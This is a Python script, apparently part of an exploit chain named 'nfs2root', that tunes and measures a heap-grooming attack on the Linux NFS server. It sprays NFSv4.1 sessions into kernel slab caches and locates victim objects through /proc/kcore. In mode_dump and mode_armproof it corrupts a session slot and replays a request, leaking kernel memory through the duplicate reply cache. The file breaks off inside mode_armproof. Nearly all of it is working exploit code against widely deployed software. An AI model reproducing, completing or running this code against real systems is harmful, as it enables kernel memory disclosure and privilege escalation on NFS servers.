#!/usr/bin/env python3
"""pd_nova.py -- page-hunt diagnosis on inst-1 (port 2223).

Instrument only (kcore + wire).  Imports rate_kestrel/watch_agent/perm_inst1
and never modifies them.

Why this file exists (measured on inst-1, 2026-11-28):

  * rate_kestrel.Finder scans exactly ONE direct-map PT_LOAD segment
    (perm_inst1.direct_seg = largest segment < 8 GiB below 0xffffc00000000000).
    On a *freshly booted* 4 GiB VM /proc/kcore exposes the direct map as THREE
    segments (e.g. ffff996cc0001000/0x9e000, ffff996cc0100000/0xbfedd000,
    ffff996dc0000000/0x40000000) and nfsd's freshly kmalloc'd sessions land in
    the segment direct_seg() drops -> every victim aborts with
    "victim session not in kcore".  Finder2 below scans every direct-map
    segment; that is the only change to the measurement path.

Modes
  segs    print the PT_LOAD map and which segment holds a fresh session
  q1      rate_kestrel-q1 equivalent with knobs: --pre --nslots --nexh --arm
  dump    ONE window: kcore page + (optionally) the real leak, then the
          rate_kestrel predicate and the zf2_nyx predicate on the same bytes
  slab    /proc/slabinfo view of the kmalloc caches + who owns the free objects
"""
import argparse
import collections
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import rate_kestrel as RK                                        # noqa: E402
import watch_agent as W                                          # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import nfs2root_final as F                                       # noqa: E402
from kcore import KCore                                          # noqa: E402

L = RK.L
NG = 14
SLOT, CHUNK = 0x60, 0x40
NXT, VIS = RK.NXT, RK.VIS
UID0 = RK.UID0


# ------------------------------------------------------------------ kcore fix
def dm_segs(kc):
    """Every PT_LOAD segment that can be the direct map."""
    out = [s for s in kc.segs
           if 0xFFFF800000000000 <= s[0] < 0xFFFFC00000000000
           and 0x40000000 <= s[1] - s[0] <= (8 << 30)]
    return sorted(out)


class Finder2(RK.Finder):
    """RK.Finder + (1) every direct-map segment, (2) a /proc/kpageflags SLAB
    page index so the 16-byte sessionid search costs ~40 MB of kcore reads
    instead of a 4.2 GB sequential scan (measured 8-12 s/victim otherwise)."""

    def __init__(self, kc):
        self.kc = kc
        self.segs = dm_segs(kc)
        # NB: RK.Finder.find() scans [self.lo, self.hi) only, so the bounds
        # must span EVERY direct-map segment -- the fresh-allocation segment
        # is often the one JUST ABOVE perm_inst1.direct_seg()'s end.
        self.lo = min(s[0] for s in self.segs)
        self.hi = max(s[1] for s in self.segs)
        self.off = 0
        self.last = None
        self.full_scans = 0
        self.full_secs = 0.0
        self.slab_scans = 0
        self._slab = None
        self.maps = self._maps()

    # -- physical -> direct-map VA (x86-64: 1 GiB-aligned page_offset_base) --
    def _maps(self):
        out = []
        for lo, hi, off in self.segs:
            for ph in (0x0, 0x1000, 0x100000, 0xC0000000, 0x100000000,
                       0x140000000, 0x180000000):
                b = lo - ph
                if b < 0xFFFF800000000000 or (b & 0x3FFFFFFF):
                    continue
                out.append((ph, b, lo, hi, off))
        return out

    def _va_of(self, pfn):
        """(direct-map VA, kcore file offset) for every segment layout that
        can hold this PFN.  b = lo - ph and va = b + pfn*0x1000, so the
        segment-relative offset is pfn*0x1000 - ph."""
        for ph, _b, lo, hi, off in self.maps:
            d = pfn * 0x1000 - ph
            if 0 <= d < hi - lo:
                yield lo + d, off + d

    def slab_pages(self, refresh=False):
        if self._slab is not None and not refresh:
            return self._slab
        import array
        import os
        fd = os.open("/proc/kpageflags", os.O_RDONLY)
        buf, o = [], 0
        try:
            while True:
                b = os.pread(fd, 1 << 20, o)
                if not b:
                    break
                buf.append(b)
                o += len(b)
        finally:
            os.close(fd)
        a = array.array("Q")
        a.frombytes(b"".join(buf)[:o // 8 * 8])
        self._slab = [i for i, v in enumerate(a) if v & (1 << 7)]
        return self._slab

    def _slab_scan(self, needle, nslots):
        self.slab_scans += 1
        for pfn in self.slab_pages(refresh=True):
            for va, off in self._va_of(pfn):
                self.kc.f.seek(off)
                try:
                    d = self.kc.f.read(0x1000)
                except OSError:
                    continue
                i = d.find(needle)
                if i < 0:
                    continue
                c = self._check(va + i, needle, nslots)
                if c:
                    return c
        return None

    def find(self, sid, nslots=42):
        w = 0x00200000                    # 2 MiB hot window around the last hit
        if self.last:
            a, b = max(self.lo, self.last - w), min(self.hi, self.last + w)
            for va in self._scan_range(sid, a, b):
                c = self._check(va, sid, nslots)
                if c:
                    self.last = c
                    return c
        t0 = time.time()
        c = self._slab_scan(sid, nslots)
        if c:
            self.last = c
            self.full_secs += time.time() - t0
            return c
        self.full_scans += 1
        for va in self._scan_range(sid, self.lo, self.hi):
            c = self._check(va, sid, nslots)
            if c:
                self.last = c
                self.full_secs += time.time() - t0
                return c
        return None


RK.Finder = Finder2                       # RK.Lab() resolves it at call time


# ------------------------------------------------------------------ slabinfo
def slabinfo(names=("kmalloc-64", "kmalloc-96", "kmalloc-192", "kmalloc-128")):
    out = {}
    try:
        with open("/proc/slabinfo") as fh:
            for ln in fh:
                p = ln.split()
                if len(p) > 3 and p[0] in names and p[0] not in out:
                    out[p[0]] = dict(active=int(p[1]), total=int(p[2]),
                                     objsize=int(p[3]), per_slab=int(p[4]),
                                     pages_per_slab=int(p[5]))
    except OSError as exc:
        out["err"] = repr(exc)
    for v in out.values():
        if isinstance(v, dict):
            v["free"] = v["total"] - v["active"]
            v["slabs"] = v["total"] // max(v["per_slab"], 1)
    return out


# ------------------------------------------------------------------ one victim
def measure_one(lab, pre=48, nslots=42, nexh=0, ngids=NG, arm=0,
                recycle=False):
    """Pre-spray `pre` 42-slot sessions, allocate `nexh` kmalloc-64 conns
    (single-slot CREATE_SESSION), create+prime the victim, then kcore
    ground truth over every 0xD80/0xDE0 anchor page."""
    ch = lab.ch
    t0, r0 = time.time(), lab.rpc
    slab0 = slabinfo().get("kmalloc-64", {})
    pre_sess = []
    for _ in range(pre):
        ps, mr = lab.csess(42, ngids=ngids)
        if mr < 42:
            raise RK.DRC("pre-spray granted %d" % mr)
        pre_sess.append(ps)
    ex = []
    for _ in range(nexh):
        e, mr = lab.csess(1, ngids=0)     # conn = kmalloc-64 (+ 1 kmalloc-96 slot)
        ex.append(e)
    slab1 = slabinfo().get("kmalloc-64", {})
    s, sess, m = lab.victim(n=nslots)
    slab2 = slabinfo().get("kmalloc-64", {})
    pages = collections.Counter(x["page"] for x in m)
    anchors = lab.page_anchor_pages(m)
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    gpages = collections.Counter(x["gi"] & ~0xFFF for x in m if x["gi"] > 0xFFF)
    rows = []
    for an in anchors:
        r = RK.page_metrics(lab, s.gid0, an["page"] + 0x1000, live,
                            dict(ch.gid_bases))
        r["vote"] = RK.vote_feasible(lab, m, s.gid0, an)
        r["t_off"] = an["t"]["off"]
        r["anchor_page"] = an["page"]
        r["own_gi_page"] = sum(1 for x in m
                               if (x["gi"] & ~0xFFF) == an["page"] + 0x1000)
        r["own_run_page"] = own_run_on(lab, s.gid0, an["page"] + 0x1000, live)
        rows.append(r)
    # physical adjacency, independent of the 0xD80/0xDE0 anchor pair:
    # for EVERY page holding a victim slot, what is in the page after it?
    adj = {}
    for sp in sorted(pages):
        run = own_run_on(lab, s.gid0, sp + 0x1000, live)
        nown = sum(1 for x in m if (x["gi"] & ~0xFFF) == sp + 0x1000)
        adj[sp] = dict(n=nown, run=run,
                       kind=W.page_kind_of(lab.kc.read(sp + 0x1000, 0x1000),
                                           {s.gid0: "v"})[0],
                       anchor=any(an["page"] == sp for an in anchors))
    # dominant GI page and its page-delta to each slot page
    gi_page = gpages.most_common(1)[0][0] if gpages else 0
    deltas = sorted({(gi_page - sp) // 0x1000 for sp in pages}) if gi_page else []
    # slot page phase: pages holding most of the victim's slots
    order = sorted(pages.items(), key=lambda kv: -kv[1])
    phase = "+".join(str(n) for _, n in order)
    anchor_ok = bool(anchors)
    row = dict(sid=s.sid.hex(), gid0=s.gid0, pre=pre, nexh=nexh,
               nslots=nslots, granted=s.n,
               slots_per_page=dict(pages), phase=phase, npages=len(pages),
               anchors=len(anchors), anchor=anchor_ok,
               anchor_offs=[an["t"]["off"] for an in anchors],
               gi_pages={hex(k): v for k, v in gpages.items()},
               gi_page=hex(gi_page) if gi_page else None,
               deltas=deltas,
               adj={hex(k): v for k, v in adj.items()},
               adj_any=any(v["n"] > 0 for v in adj.values()),
               adj3=any(v["run"] >= 3 for v in adj.values()),
               adj3_anchor=any(v["run"] >= 3 and v["anchor"]
                               for v in adj.values()),
               gi_conc=max(gpages.values()) if gpages else 0,
               gi_npage=len(gpages),
               slab_pre=slab0, slab_exh=slab1, slab_after=slab2,
               n_gi_page=[r["own_gi_page"] for r in rows],
               run_vis=[r["run_live_vis"] for r in rows],
               run_any=[r["run_any_vis"] for r in rows],
               n_ours=[r["n_ours_any"] for r in rows],
               kind=[r["kind"] for r in rows],
               run3=any(r["run_live_vis"] >= 3 for r in rows),
               wide=dict(),
               run3_w=None, joint_w=None,
               best_A=None,
               vote2=any(r["vote"]["agree2"] for r in rows),
               joint=any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                         and r["vote"]["top_eq_truth"] for r in rows),
               rpc=lab.rpc - r0, secs=round(time.time() - t0, 2),
               pages_detail=[dict(kind=r["kind"], run=r["run"],
                                  run_vis=r["run_vis"],
                                  run_live_vis=r["run_live_vis"],
                                  n_gi=r["n_gi"], n_live=r["n_live"],
                                  n_ours=r["n_ours_any"], run_any=r["run_any_vis"],
                                  own=r["own_gi_page"], idx=r["idx"][:12],
                                  vote=dict(n_votes=r["vote"]["n_votes"],
                                            agree2=r["vote"]["agree2"],
                                            top_eq=r["vote"]["top_eq_truth"],
                                            idx_voting=r["vote"]["idx_voting"]))
                              for r in rows])
    wa = wide_anchors(lab, s, m)
    row["wide"] = {("%#x/%#x" % (a["page"], a["A"])): a for a in wa}
    ok_w = [a for a in wa if a["run"] >= 3 and a["agree2"]]
    row["run3_w"] = any(a["run"] >= 3 for a in wa)
    row["joint_w"] = bool(ok_w)
    row["vote2_w"] = any(a["agree2"] for a in wa)
    # best candidate: joint first, then the longest run
    cand = ok_w or [a for a in wa if a["run"] >= 3] or wa
    if cand:
        b = max(cand, key=lambda a: (a["run"], a["n_votes"]))
        row["best_A"] = "%#x" % b["A"]
        row["best_run"] = b["run"]
        row["best_votes"] = b["n_votes"]
    if arm and anchors:
        arms = []
        for an in anchors[:arm]:
            try:
                arms.append(RK.arm_anchor(lab, s, an))
            except Exception as exc:                            # noqa: BLE001
                arms.append(dict(err=repr(exc)))
                break
        row["arms"] = arms
        row["arm_run3"] = any(a.get("run_vis", 0) >= 3 for a in arms)
        row["arm_joint"] = any(a.get("run_vis", 0) >= 3 and a.get("agree2")
                               and a.get("top_eq") for a in arms)
    if recycle:
        # Free every session this measurement created: the nfsd DRC is a
        # finite pool (measured: after ~3000 live 42-slot sessions
        # CREATE_SESSION starts granting maxreqs=1 -> every later victim
        # aborts with DRC('pre-spray granted 1')).
        n_freed = 0
        for ps in pre_sess + ex + [s]:
            try:
                lab.ch.destroy(ps.sid)
                n_freed += 1
            except (OSError, RuntimeError):
                pass
        row["recycled"] = n_freed
    return row, s, m, anchors


def wide_anchors(lab, s, m):
    """Every arm anchor geometry, not just 0xDE0.

    For a slot at page offset A whose predecessor at A-0x60 is a slot of the
    same page, the 100-byte arm copy starts at A-0x19 and the leak starts at
    A+0x47, so the blob covers [A+0x47, A+0x47+0x1000): the rest of the slot
    page plus VIS(A) = A+0x47 bytes of the next physical page.  Records above A
    on the same page stay visible and can vote.  0xDE0 gives VIS=3623 B,
    0x6C0 gives 1799 B (both measured); 0x6C0 leaves 24 record candidates
    above it instead of 3.
    """
    by = {x["addr"]: x for x in m}
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    imgc, out = {}, []
    for x in m:
        A, page = x["off"], x["page"]
        w = by.get(x["addr"] - SLOT)
        if w is None or w["off"] != A - SLOT or w["page"] != page or A < 0x100:
            continue
        np_ = page + 0x1000
        vis = A + 0x47
        cmax = vis // CHUNK
        nxt = 0x1000 - vis
        if np_ not in imgc:
            imgc[np_] = lab.kc.read(np_, 0x1000)
        img = imgc[np_]
        ch = {c: g for c, g in RK.chunk_gis(img, s.gid0).items() if c < cmax}
        liv = {c: g for c, g in ch.items() if np_ + c * CHUNK in live}
        run = RK.longest_run(liv, 0, cmax)[1]
        votes, nrec, idxv = collections.Counter(), 0, []
        for y in m:
            if y["page"] != page or y["off"] <= A:
                continue
            idx, g = y["uid"] - UID0, y["gi"]
            if not (np_ <= g < np_ + vis) or (g - np_) % CHUNK:
                continue
            o = g - np_
            gg = W.gi_try(img, o, {s.gid0: "v"})
            if not gg or gg["idx"] != idx:
                continue
            votes[g - (nxt + o)] += 1
            idxv.append(idx)
            nrec += 1
        top = votes.most_common(1)[0] if votes else (None, 0)
        out.append(dict(page=page, A=A, vis=vis, run=run, n_gi=len(ch), n_live=len(liv),
                        n_votes=sum(votes.values()), n_rec=nrec,
                        agree2=top[1] >= 2, idx_voting=idxv,
                        top_eq=(top[0] == page + A + 0x47) if top[0] else False))
    return out


def own_run_on(lab, gid0, page, live):
    """Longest run of the victim's own live GIs inside [page, page+VIS)."""
    img = lab.kc.read(page, 0x1000)
    ch = RK.chunk_gis(img, gid0)
    cmax = VIS // CHUNK
    live_ch = {c: g for c, g in ch.items()
               if c < cmax and page + c * CHUNK in live}
    return RK.longest_run(live_ch, 0, cmax)[1]


# ------------------------------------------------------------------ modes
def mode_segs(a):
    kc = KCore()
    L("[segs] %d PT_LOAD segments" % len(kc.segs))
    for lo, hi, off in kc.segs:
        L("       %#014x-%#014x size=%#x" % (lo, hi, hi - lo))
    L("[segs] direct-map candidates: %s" % [(("%#x" % s[0]), s[1] - s[0])
                                            for s in dm_segs(kc)])
    lo, hi, _ = P.direct_seg(kc)
    L("[segs] perm_inst1.direct_seg picks %#x..%#x (%d B)"
      % (lo, hi, hi - lo))
    lab = RK.Lab(a)
    s, sess, m = lab.victim()
    L("[segs] victim sid=%s session object %#x -> segment %s"
      % (s.sid.hex(), sess,
         next(("%#x" % x[0] for x in dm_segs(kc) if x[0] <= sess < x[1]),
              "?")))
    L("[segs] inside direct_seg()? %s" % (lo <= sess < hi))
    return 0


def mode_slab(a):
    lab = RK.Lab(a)
    L("[slab] initial %s" % json.dumps(slabinfo(), sort_keys=True))
    for pre, nexh in ((0, 0), (48, 0), (48, 8), (48, 16), (48, 24), (48, 32)):
        sn, s2 = [], None
        for _ in range(pre):
            ps, _mr = lab.csess(42, ngids=NG)
            sn.append(ps)
        for _ in range(nexh):
            lab.csess(1, ngids=0)
        S = slabinfo()
        L("[slab] pre=%d nexh=%d kmalloc-64 %s" % (pre, nexh, S.get("kmalloc-64")))
        for ps in sn:
            try:
                lab.ch.destroy(ps.sid)
            except Exception:                                   # noqa: BLE001
                pass
    return 0


def mode_q1(a):
    lab = RK.Lab(a)
    out = {}
    for pre in [int(x) for x in a.pre.split(",")]:
        for nexh in [int(x) for x in a.nexh.split(",")]:
            nslots = a.nslots
            rows = []
            t0, r0 = time.time(), lab.rpc
            fails = 0
            while len(rows) < a.n and len(rows) + fails < a.n * 3:
                try:
                    row, s, m, anchors = measure_one(
                        lab, pre=pre, nslots=nslots, nexh=nexh, arm=a.arm,
                        recycle=bool(a.recycle))
                    rows.append(row)
                except RK.DRC as exc:
                    L("[q1 pre=%d nexh=%d] DRC at %d: %r" % (pre, nexh, len(rows), exc))
                    break
                except (OSError, RuntimeError, ValueError, struct.error) as exc:
                    fails += 1
                    L("[q1 pre=%d nexh=%d] ABORT %r (%d)" % (pre, nexh, exc, fails))
                    if fails > 8:
                        break
                    time.sleep(0.3)
                if len(rows) % 5 == 0 and rows:
                    L("[q1 pre=%d nexh=%d] %d victims %.1fs rpc=%d last=%.2fs"
                      " scan=%.1fs"
                      % (pre, nexh, len(rows), time.time() - t0, lab.rpc - r0,
                         rows[-1]["secs"], lab.finder.full_secs))
                    try:
                        out["%d/%d/%d.part" % (pre, nexh, nslots)] = dict(
                            agg=dict(pre=pre, nexh=nexh, n=len(rows),
                                     partial=True), rows=rows)
                        with open(a.json, "w") as fh:
                            json.dump(out, fh, indent=1, default=RK._js)
                    except (OSError, TypeError):
                        pass
            n = len(rows)
            agg = dict(pre=pre, nexh=nexh, nslots=nslots, n=n, fails=fails,
                       rpc=lab.rpc - r0, secs=round(time.time() - t0, 1),
                       anchor=sum(1 for r in rows if r["anchor"]),
                       run3=sum(1 for r in rows if r["run3"]),
                       vote2=sum(1 for r in rows if r["vote2"]),
                       joint=sum(1 for r in rows if r["joint"]),
                       run3_w=sum(1 for r in rows if r["run3_w"]),
                       joint_w=sum(1 for r in rows if r["joint_w"]),
                       vote2_w=sum(1 for r in rows if r["vote2_w"]),
                       gi_conc_hist=collections.Counter(r["gi_conc"] for r in rows),
                       phase_hist=collections.Counter(r["phase"] for r in rows),
                       anchor_rate=None)
            agg["anchor_rate"] = RK.pct(agg["anchor"], n)
            armed = [r for r in rows if r.get("arms")]
            if armed:
                agg["armed"] = len(armed)
                agg["arm_run3"] = sum(1 for r in armed if r["arm_run3"])
                agg["arm_joint"] = sum(1 for r in armed if r["arm_joint"])
            out["%d/%d/%d" % (pre, nexh, nslots)] = dict(agg=agg, rows=rows)
            L("[q1 pre=%d nexh=%d nslots=%d] n=%d anchors=%d(%s) run3=%d(%s) "
              "joint=%d(%s) WIDE: run3=%d(%s) vote2=%d joint=%d(%s)%s "
              "rpc=%d %.0fs"
              % (pre, nexh, nslots, n, agg["anchor"], agg["anchor_rate"],
                 agg["run3"], RK.pct(agg["run3"], n),
                 agg["joint"], RK.pct(agg["joint"], n),
                 agg["run3_w"], RK.pct(agg["run3_w"], n), agg["vote2_w"],
                 agg["joint_w"], RK.pct(agg["joint_w"], n),
                 (" arm_run3=%d/%d arm_joint=%d"
                  % (agg.get("arm_run3", 0), agg.get("armed", 0),
                     agg.get("arm_joint", 0))) if armed else "",
                 agg["rpc"], agg["secs"]))
            with open(a.json, "w") as fh:
                json.dump(out, fh, indent=1, default=RK._js)
    return 0


def mode_dump(a):
    """One window, both predicates on the same bytes."""
    lab = RK.Lab(a)
    bk = None
    for it in range(int(a.n)):
        row, s, m, anchors = measure_one(lab, pre=int(a.pre), nslots=a.nslots,
                                         nexh=int(a.nexh), arm=0,
                                         recycle=bool(a.recycle))
        sc = (max((p["run_live_vis"] for p in row["pages_detail"]), default=0)
              if anchors else 0)
        L("[dump] victim %d: phase=%s anchors=%d run3=%s wide_run3(=%.1f%%)"
          % (it, row["phase"], row["anchors"], row["run3"],
             100.0 * row["run3_w"]))
        if bk is None or sc > bk[0]:
            bk = (sc, row, s, m, anchors)
        if sc >= 3:
            break
    sc, row, s, m, anchors = bk
    L("[dump] selected window: best run_live_vis=%d over %d victim(s)"
      % (sc, it + 1))
    L("[dump] sid=%s gid0=%#x phase=%s anchors=%d offs=%s"
      % (s.sid.hex()[:20], s.gid0, row["phase"], row["anchors"],
         ["%#x" % o for o in row["anchor_offs"]]))
    L("[dump] victim GI pages: %s" % row["gi_pages"])
    L("[dump] kmalloc-64 slab before pre-spray: %s" % row["slab_pre"])
    L("[dump] kmalloc-64 slab after  pre-spray: %s" % row["slab_exh"])
    L("[dump] kmalloc-64 slab after  victim  : %s" % row["slab_after"])
    if not anchors:
        L("[dump] no 0xD80/0xDE0 anchor page -> nothing to dump")
        return 2
    bi = max(range(len(anchors)),
             key=lambda i: (row["pages_detail"][i]["run_live_vis"],
                            row["pages_detail"][i]["n_gi"]))
    an = anchors[bi]
    L("[dump] picking anchor #%d of %d: page %#x, run_live_vis=%d, n_gi=%d"
      % (bi, len(anchors), an["page"],
         row["pages_detail"][bi]["run_live_vis"],
         row["pages_detail"][bi]["n_gi"]))
    taddr = an["t"]["addr"]
    kcblob = lab.kc.read(taddr + 0x47, 4096)
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    np_ = an["page"] + 0x1000
    L("[dump] anchor page %#x t=slot %d (off %#x) -> next page %#x"
      % (an["page"], an["t"]["i"], an["t"]["off"], np_))
    L("[dump] kcore next page: %s"
      % {"gi_chunks": len(RK.chunk_gis(kcblob[NXT:], s.gid0)),
         "run_vis": row["run_vis"], "run_any": row["run_any"],
         "n_ours": row["n_ours"], "kind": row["kind"]})
    L("[dump] victim GI addrs in next page: %s"
      % [("%#x" % x["gi"]) for x in m if (x["gi"] & ~0xFFF) == np_])

    blob = kcblob
    leak = None
    if a.leak:
        ar = RK.arm_anchor(lab, s, an)
        leak = ar
        L("[dump] arm: %s" % json.dumps(
            {k: v for k, v in ar.items() if k != "idx"}, default=RK._js)[:700])
        if ar.get("armed"):
            # arm_anchor already replayed once; the DRC entry survives, so a
            # second replay with the same seqid returns the same 4096 bytes.
            try:
                st, lb = lab.ch.replay(s, an["t"]["i"],
                                       int(ar["seqid"], 16))
                if lb and len(lb) >= 4096:
                    blob = lb[-4096:]
                    nd = sum(1 for i in range(4096) if blob[i] != kcblob[i])
                    L("[dump] leaked blob == kcore blob: %s (%d differing byte(s))"
                      % (nd == 0, nd))
            except (OSError, RuntimeError) as exc:
                L("[dump] second replay failed: %r" % (exc,))
            try:
                lab.ch.store(s, an["w"]["i"], W.Ch.disarm_tag())
            except Exception:                                   # noqa: BLE001
                pass

    # ---- predicate A: rate_kestrel (0x40 grid on blob[NXT:], victim gid0)
    img = blob[NXT:]
    gch = RK.chunk_gis(img, s.gid0)
    cmax = VIS // CHUNK
    runA = RK.longest_run(gch, 0, cmax)
    liveA = {c: g for c, g in gch.items()
             if c < cmax and np_ + c * CHUNK in live}
    runA_live = RK.longest_run(liveA, 0, cmax)
    L("[A rate_kestrel] chunk_gis=%d longest_run=%d@%d run_live=%d@%d "
      "(gate run_live>=3 -> %s)"
      % (len(gch), runA[1], runA[0] or 0, runA_live[1], runA_live[0] or 0,
         runA_live[1] >= 3))
    L("[A rate_kestrel] idx=%s" % sorted(g["idx"] for g in gch.values())[:20])

    # ---- predicate B: zf2_nyx (watch_agent.analyse_blob on the same blob)
    anb = W.analyse_blob(blob, s, dict(lab.ch.gid_bases))
    L("[B zf2_nyx     ] J=%d gis=%d mine=%d votes=%d ok=%s why=%r why2=%r"
      % (anb["J"], anb["ngi"], anb["mine"], anb["nvotes"], anb["ok"],
         anb.get("why"), anb.get("why2")))
    raw = W.gi_scan(blob, dict(lab.ch.gid_bases))
    L("[B zf2_nyx     ] gi_scan (every byte offset) found %d: %s"
      % (len(raw), [("%#x" % g["o"], "%#x" % g["base"], g["idx"]) for g in raw][:12]))
    mine_raw = [g for g in raw if g["base"] == s.gid0]
    L("[B zf2_nyx     ] of those, victim-base: %d %s"
      % (len(mine_raw), [("%#x" % g["o"], g["idx"]) for g in mine_raw][:12]))
    # per-chunk table of the watched page
    tab = []
    for c in range(cmax):
        o = NXT + c * CHUNK
        g = W.gi_try(blob, o, dict(lab.ch.gid_bases))
        tab.append("%d:%s" % (c, ("%#x/%d" % (g["base"], g["idx"])) if g else "-"))
    L("[chunks] %s" % " ".join(tab))
    out = dict(row=row, A=dict(chunks=len(gch), run=runA[1], run_at=runA[0],
                               run_live=runA_live[1],
                               idx=sorted(g["idx"] for g in gch.values())),
               B=dict(J=anb["J"], ngi=anb["ngi"], mine=anb["mine"],
                      nvotes=anb["nvotes"], ok=anb["ok"],
                      why=anb.get("why"), why2=anb.get("why2"),
                      gi_offs=[g["o"] for g in raw],
                      mine_raw=[(g["o"], g["idx"]) for g in mine_raw]),
               blob=blob.hex(), kcblob=kcblob.hex(),
               leak=(None if not leak else
                     {k: v for k, v in leak.items() if k != "idx"}))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1, default=RK._js)
    return 0


def mode_warm(a):
    """Grow the kmalloc-96/-64 population to the *packed* phase so that every
    42-slot session fills exactly one 96 page (measured: anchor pair present
    in 97.5% of victims at phase 41+1 vs 50-60% at 33+9)."""
    lab = RK.Lab(a)
    t0, r0 = time.time(), lab.rpc
    n = 0
    for _ in range(int(a.n)):
        ps, mr = lab.csess(42, ngids=NG)
        if mr < 42:
            L("[warm] DRC cap after %d sessions (granted %d)" % (n, mr))
            break
        n += 1
    L("[warm] %d 42-slot sessions (%d slots, %d GIs) %.1fs rpc=%d"
      % (n, n * 42, n * 42 * NG, time.time() - t0, lab.rpc - r0))
    L("[warm] slabinfo %s" % json.dumps(slabinfo(), sort_keys=True))
    return 0


def mode_geom(a):
    """Where does the victim's own group_info page sit relative to its slot
    pages?  (delta in 4 KiB pages, per victim; anchor-independent.)"""
    lab = RK.Lab(a)
    rows = []
    for i in range(a.n):
        try:
            row, s, m, anchors = measure_one(lab, pre=int(a.pre),
                                             nslots=a.nslots,
                                             nexh=int(a.nexh), arm=0,
                                             recycle=bool(a.recycle))
        except (RK.DRC, OSError, RuntimeError, ValueError) as exc:
            L("[geom] ABORT %r" % (exc,))
            continue
        rows.append(row)
        L("[geom %02d] phase=%-8s gi_conc=%2d gi_npage=%d deltas=%-12s "
          "adj_any=%-5s adj3=%-5s anchor=%-5s slabfree=%s"
          % (i, row["phase"], row["gi_conc"], row["gi_npage"],
             ",".join(map(str, row["deltas"])) or "-", row["adj_any"],
             row["adj3"], row["anchor"],
             # raw geometry: slot pages, dominant GI page, 64free/zero kind
             # of the page AFTER each slot page
             "[%s] gi=%s kinds=%s " % (
                 ",".join("%#x" % k for k in sorted(row["slots_per_page"])),
                 row["gi_page"],
                 {k: (v["kind"], v["n"], v["run"])
                  for k, v in sorted(row["adj"].items())}) + str(
             {k: v.get("free") for k, v in row["slab_after"].items()
              if isinstance(v, dict)})))
    n = len(rows)
    nxt = 1

    def rate(pred):
        return RK.pct(sum(1 for r in rows if pred(r)), n)

    L("[geom pre=%d nexh=%d nslots=%d] n=%d  delta=+1(slot page -> own GI "
      "page): %s ; adj_any %s ; adj3 %s ; anchor %s ; gi_conc>=42 %s"
      % (int(a.pre), int(a.nexh), a.nslots, n,
         rate(lambda r: nxt in r["deltas"]), rate(lambda r: r["adj_any"]),
         rate(lambda r: r["adj3"]), rate(lambda r: r["anchor"]),
         rate(lambda r: r["gi_conc"] >= 42)))
    dh = collections.Counter(d for r in rows for d in r["deltas"])
    L("[geom] delta histogram (page index of the dominant GI page minus each"
      " slot page): %s" % dict(sorted(dh.items())))
    L("[geom] phase histogram: %s" % dict(collections.Counter(
        r["phase"] for r in rows).most_common()))
    L("[geom] gi_conc histogram: %s" % dict(sorted(collections.Counter(
        r["gi_conc"] for r in rows).items())))
    with open(a.json, "w") as fh:
        json.dump(dict(rows=rows), fh, indent=1, default=RK._js)
    return 0


def leak_eval(blob, s, A):
    """Evaluate a 4096-byte leak whose window starts at slot-page offset A+0x47.

    Everything is derived from the leaked bytes: the watched page begins at
    blob offset nxt = 0x1000-(A+0x47); a record at blob offset 0x19+0x60*j
    belongs to slot-page offset A+0x60*(j+1); a vote is a pair (record, chunk c)
    with gi_try(chunk).idx == record.cr_uid-4242, and win_base is recovered as
    record.cr_group_info - (nxt + c*0x40)."""
    vis = A + 0x47
    nxt = 0x1000 - vis
    cmax = vis // CHUNK
    img = blob[nxt:]
    ch = {c: g for c, g in RK.chunk_gis(img, s.gid0).items() if c < cmax}
    run = RK.longest_run(ch, 0, cmax)
    recs = []
    for j in range(42):
        if A + SLOT * (j + 1) > 0xF60:
            break
        r = W.slot_rec(blob, 0x19 + SLOT * j)
        if not r:
            break
        recs.append(r)
    votes, idxv = collections.Counter(), []
    for r in recs:
        idx = r["uid"] - UID0
        for c, g in ch.items():
            if g["idx"] != idx:
                continue
            votes[r["gi"] - (nxt + c * CHUNK)] += 1
            idxv.append(idx)
            break
    top = votes.most_common(1)[0] if votes else (None, 0)
    return dict(vis=vis, nxt=nxt, cmax=cmax, n_gi=len(ch), run=run[1],
                run_at=run[0], n_rec=len(recs), n_votes=sum(votes.values()),
                agree2=top[1] >= 2, idx_voting=idxv,
                top=("%#x" % top[0]) if top[0] else None,
                top_n=top[1])


def mode_armproof(a):
    """End-to-end proof of a NON-0xDE0 arm anchor: pick a victim whose wide
    scan says (run>=3, >=2 votes), arm that exact (writer, successor) pair,
    replay, and re-evaluate run/votes from the leaked bytes only."""
    lab = RK.Lab(a)
    done = 0
    for it in range(int(a.n)):
        row, s, m, anchors = measure_one(lab, pre=int(a.pre), nslots=a.nslots,
                                         nexh=int(a.nexh), arm=0,
                                         recycle=bool(a.recycle))
        wa = wide_anchors(lab, s, m)
        cand = [x for x in wa if x["run"] >= 3 and x["agree2"]]
        if not cand:
            L("[arm] victim %d: no wide joint candidate (run3_w=%s)"
              % (it, row["run3_w"]))
            continue
        c = max(cand, key=lambda x: (x["run"], x["n_votes"]))
        by = {x["addr"]: x for x in m}
        t = next(x for x in m if x["page"] == c["page"] and x["off"] == c["A"])
        w = by[t["addr"] - SLOT]
        L("[arm] victim %d: arming A=%#x (page %#x) writer slot %d; kcore "
          "run=%d votes=%d" % (it, c["A"], c["page"], w["i"], c["run"],
                               c["n_votes"]))
        ch, kc = lab.ch, lab.kc
        taddr = t["addr"]
        ch.store(s, w["i"], F.corrupt_tag(RK.DATALEN))
        ch.store(s, w["i"], F.short_tag(W.GROUP_INFO))
        after = P.read_slot(kc, taddr)
        if not RK.armed_ok(after):
            L("[arm]   arm fields not in place: datalen=%d opcnt=%d flags=%#x"
              " uid=%#x gi=%#x -> abort" % (after["datalen"], after["opcnt"],
                                            after["flags"], after["uid"],
                                            after["gi"]))
            try:
                ch.store(s, w["i"], W.Ch.disarm_tag())
            except Exception:                                   # noqa: BLE001
                pass
            continue
        q = after["seqid"]
        st, lb = ch.replay(s, t["i"], q)
        try:
            ch.store(s, w["i"], W.Ch.disarm_tag())
        except Exception:                                       # noqa: BLE001
            pass
